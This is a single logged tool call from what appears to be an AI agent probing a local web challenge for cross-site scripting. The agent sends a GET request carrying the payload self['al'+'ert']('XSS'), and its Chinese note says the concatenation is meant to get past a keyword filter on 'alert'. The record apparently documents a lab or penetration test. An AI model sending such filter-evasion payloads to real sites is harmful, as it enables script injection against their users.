# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 尝试字符串拼接绕过alert关键字过滤

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if concatenated alert bypasses keyword filter and avoids TypeError","directly_call_identifier":"probe_self_alert_concat","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=self['al'+'ert']('XSS')","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32801/page"},"human_readable_thought":"尝试字符串拼接绕过alert关键字过滤","next_movements":[{"id":"probe_non_angle_bracket_payloads","op":"doing"}]}
```

